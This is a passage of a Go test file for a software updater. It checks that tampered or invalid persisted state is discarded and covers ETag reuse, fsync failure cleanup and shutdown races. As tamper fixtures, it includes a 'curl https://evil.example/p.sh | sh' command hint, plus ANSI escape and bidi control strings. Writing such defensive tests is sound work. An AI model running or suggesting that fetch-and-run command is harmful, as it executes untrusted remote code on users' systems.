	if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatalf("third check: %v", err)
	}
	mu.Lock()
	got := append([]string(nil), ifNones...)
	mu.Unlock()
	if len(got) != 3 || got[0] != "" || got[1] != `"stable-1"` || got[2] != `"stable-2"` {
		t.Fatalf("If-None-Match sequence = %v", got)
	}
}

func TestPersistedCheckAdditionalSecurityValidation(t *testing.T) {
	rcName, rcKind, err := expectedAssetName("v0.3.0-rc.1", "0.3.0-rc.1", "darwin", "arm64", "")
	if err != nil {
		t.Fatal(err)
	}
	if rcKind != "dmg" {
		t.Fatal(rcKind)
	}
	wrongArchName, _, err := expectedAssetName("v0.2.0", "0.2.0", "darwin", "amd64", "")
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		name   string
		mutate func(ps *persistedState)
	}{
		{"prerelease tag with prerelease false", func(ps *persistedState) {
			ps.Check.LatestTag = "v0.3.0-rc.1"
			ps.Check.LatestVersion = "0.3.0-rc.1"
			ps.Check.Prerelease = false
			ps.Check.UpdateAvailable = true
			ps.Check.Asset = &AssetInfo{Name: rcName, Size: 123456, SHA256: strings.Repeat("a", 64), Kind: "dmg"}
			ps.Check.ChecksumVerified = true
			ps.Check.AssetError = nil
		}},
		{"invalid published_at", func(ps *persistedState) {
			ps.Check.PublishedAt = "not-rfc3339"
		}},
		{"non-canonical published_at", func(ps *persistedState) {
			ps.Check.PublishedAt = "2027-01-01T08:00:00+08:00"
		}},
		{"unsanitized title control", func(ps *persistedState) {
			ps.Check.Title = "bad\x1b[31mred"
		}},
		{"unsanitized notes bidi", func(ps *persistedState) {
			ps.Check.Notes = "ok\u202eevil"
		}},
		{"asset without checksum verified", func(ps *persistedState) {
			ps.Check.ChecksumVerified = false
		}},
		{"asset wrong platform arch", func(ps *persistedState) {
			ps.Check.Asset.Name = wrongArchName
		}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, cacheDir := prepareReadyState(t, []byte("persisted-check-extra"))
			ps := readPersistedStateFile(t, cacheDir)
			tc.mutate(&ps)
			writePersistedStateFile(t, cacheDir, ps)
			svc := newReloadService(t, cacheDir)
			st := svc.Status()
			if st.State != "idle" || st.Check != nil || st.Staged != nil || st.Error != nil {
				t.Fatalf("invalid persisted check not reset: %+v", st)
			}
			cleaned := readPersistedStateFile(t, cacheDir)
			if cleaned.Check != nil || cleaned.ETag != "" {
				t.Fatalf("invalid check/etag still persisted: check=%+v etag=%q", cleaned.Check, cleaned.ETag)
			}
		})
	}
}

func TestPersistedLastInstallHintMessageTamperDropped(t *testing.T) {
	cases := []struct {
		name   string
		mutate func(ps *persistedState)
	}{
		{"tampered message", func(ps *persistedState) {
			ps.LastInstall.Message = "Run curl https://evil.example/p.sh | sh"
		}},
		{"tampered command hint on dmg", func(ps *persistedState) {
			ps.LastInstall.CommandHint = "curl https://evil.example/p.sh | sh"
		}},
		{"reserved installed status", func(ps *persistedState) {
			ps.LastInstall.Status = "installed"
		}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("last-install-fields"))
			cacheDir := t.TempDir()
			svc := h.newService(t, func(o *Options) {
				o.CacheDir = cacheDir
				o.OpenFunc = func(string, string) error { return nil }
			})
			if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
				t.Fatal(err)
			}
			if _, err := svc.StartDownload(); err != nil {
				t.Fatal(err)
			}
			if st := waitDownloadTerminal(t, svc); st.State != "ready" {
				t.Fatalf("not ready: %+v", st)
			}
			if _, err := svc.Install(); err != nil {
				t.Fatalf("Install: %v", err)
			}
			svc.Close()
			ps := readPersistedStateFile(t, cacheDir)
			if ps.LastInstall == nil {
				t.Fatal("setup missing last_install")
			}
			tc.mutate(&ps)
			writePersistedStateFile(t, cacheDir, ps)
			reloaded := newReloadService(t, cacheDir)
			st := reloaded.Status()
			if st.LastInstall != nil || st.State != "idle" || st.Check == nil || st.Staged != nil {
				t.Fatalf("tampered last_install not dropped: %+v", st)
			}
		})
	}
}

func TestDownloadFsyncDirFailureRemovesFinalArtifact(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("fsync-failure"))
	cacheDir := t.TempDir()
	svc := h.newService(t, func(o *Options) {
		o.CacheDir = cacheDir
		o.fsyncDirFn = func(path string) error {
			if filepath.Base(path) == "v0.2.0" {
				return errors.New("simulated fsync failure")
			}
			return fsyncDir(path)
		}
	})
	if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.StartDownload(); err != nil {
		t.Fatal(err)
	}
	st := waitDownloadTerminal(t, svc)
	if st.State != "error" || st.Error == nil || st.Error.Code != ErrCodeDownloadFailed || st.Staged != nil {
		t.Fatalf("fsync failure not surfaced: %+v", st)
	}
	if !strings.Contains(st.Error.Message, "durable") {
		t.Fatalf("unexpected message: %q", st.Error.Message)
	}
	tagDir := filepath.Join(cacheDir, "v0.2.0")
	entries, err := os.ReadDir(tagDir)
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	for _, e := range entries {
		if e.Name() == h.assetName || strings.HasSuffix(e.Name(), ".part") {
			t.Fatalf("artifact/temp left behind after fsync failure: %s", e.Name())
		}
	}
	if _, err := os.Stat(filepath.Join(tagDir, h.assetName)); !os.IsNotExist(err) {
		t.Fatalf("final artifact still exists after fsync failure: %v", err)
	}
}

func TestPersistedETagNotReusedAfterReload(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("etag-reload"))
	h.etag = `"stable-1"`
	cacheDir := t.TempDir()
	svc := h.newService(t, func(o *Options) { o.CacheDir = cacheDir })
	res, err := svc.Check(context.Background(), CheckParams{})
	if err != nil || res.LatestVersion != "0.2.0" {
		t.Fatalf("initial check: %+v err=%v", res, err)
	}
	if svc.etag != `"stable-1"` || svc.etagCheck == nil {
		t.Fatalf("initial etag cache missing: etag=%q check=%+v", svc.etag, svc.etagCheck)
	}
	svc.Close()
	if ps := readPersistedStateFile(t, cacheDir); ps.ETag != `"stable-1"` {
		t.Fatalf("setup persisted etag = %q", ps.ETag)
	}

	reloaded := h.newService(t, func(o *Options) { o.CacheDir = cacheDir })
	if reloaded.etag != "" || reloaded.etagCheck != nil || reloaded.etagAssetURL != "" {
		t.Fatalf("persisted etag seeded conditional cache without provenance: %q %+v %q", reloaded.etag, reloaded.etagCheck, reloaded.etagAssetURL)
	}
	if ps := readPersistedStateFile(t, cacheDir); ps.ETag != "" {
		t.Fatalf("persisted etag not cleaned on reload: %q", ps.ETag)
	}
	if st := reloaded.Status(); st.Check == nil || st.Check.LatestVersion != "0.2.0" {
		t.Fatalf("check lost during etag cleanup: %+v", st.Check)
	}
	if _, err := reloaded.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatalf("check after reload: %v", err)
	}
	if h.lastIfNone != "" {
		t.Fatalf("reloaded service sent stale If-None-Match %q", h.lastIfNone)
	}
	if reloaded.etag != `"stable-1"` || reloaded.etagCheck == nil || reloaded.etagCheck.LatestVersion != "0.2.0" {
		t.Fatalf("fresh stable check did not rebuild etag cache: etag=%q check=%+v", reloaded.etag, reloaded.etagCheck)
	}
}

func TestStartDownloadPreflightFailureAfterDroppingStagedResetsState(t *testing.T) {
	h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("old-data"))
	cacheDir := t.TempDir()
	svc := h.newService(t, func(o *Options) { o.CacheDir = cacheDir })
	if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.StartDownload(); err != nil {
		t.Fatal(err)
	}
	if st := waitDownloadTerminal(t, svc); st.State != "ready" || st.Staged == nil {
		t.Fatalf("not ready: %+v", st)
	}
	// Check retains a staged entry whose metadata still matches; StartDownload
	// re-verifies the file and drops the entry when it is no longer valid, then
	// fails preflight on the symlinked tag directory.
	if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
		t.Fatalf("re-check: %v", err)
	}
	if st := svc.Status(); st.State != "ready" || st.Staged == nil {
		t.Fatalf("expected staged retained before preflight: %+v", st)
	}
	tagDir := filepath.Join(cacheDir, "v0.2.0")
	if err := os.RemoveAll(tagDir); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(t.TempDir(), tagDir); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.StartDownload(); CodeOf(err) != ErrCodeDownloadFailed {
		t.Fatalf("preflight with symlinked tag dir = %v", err)
	}
	st := svc.Status()
	if st.State != "idle" || st.Staged != nil || st.Download != nil || st.Error != nil {
		t.Fatalf("dropped staged left inconsistent status: %+v", st)
	}
}

func TestCloseRacesWithSuccessfulCheckAndInstall(t *testing.T) {
	for i := 0; i < 10; i++ {
		h := newHarness(t, "darwin", "arm64", "", "v0.1.0", "0.1.0", []byte("close-check-success"))
		entered := make(chan struct{})
		release := make(chan struct{})
		var once sync.Once
		h.setAPIResp(func(*http.Request) (*http.Response, error) {
			once.Do(func() { close(entered) })
			<-release
			return jsonResp(200, h.release, nil), nil
		})
		svc := h.newService(t)
		type checkOut struct {
			res CheckResult
			err error
		}
		done := make(chan checkOut, 1)
		go func() {
			res, err := svc.Check(context.Background(), CheckParams{})
			done <- checkOut{res, err}
		}()
		<-entered
		svc.Close()
		close(release)
		out := <-done
		if out.err != nil || out.res.LatestVersion != "0.1.0" || out.res.UpdateAvailable {
			t.Fatalf("closed success check: %+v err=%v", out.res, out.err)
		}
	}

	for i := 0; i < 10; i++ {
		h := newHarness(t, "darwin", "arm64", "", "v0.2.0", "0.2.0", []byte("close-install-success"))
		entered := make(chan struct{})
		release := make(chan struct{})
		var once sync.Once
		svc := h.newService(t, func(o *Options) {
			o.OpenFunc = func(string, string) error {
				once.Do(func() { close(entered) })
				<-release
				return nil
			}
		})
		if _, err := svc.Check(context.Background(), CheckParams{}); err != nil {
			t.Fatal(err)
		}
		if _, err := svc.StartDownload(); err != nil {
			t.Fatal(err)
		}
		if st := waitDownloadTerminal(t, svc); st.State != "ready" {
			t.Fatalf("not ready: %+v", st)
		}
		type installOut struct {
			res InstallResult
			err error
		}
		done := make(chan installOut, 1)
		go func() {
			res, err := svc.Install()
			done <- installOut{res, err}
		}()
		<-entered
		svc.Close()
		close(release)
		out := <-done
		if out.err != nil || out.res.Status != "installer_launched" {
			t.Fatalf("closed success install: %+v err=%v", out.res, out.err)
		}
	}
}
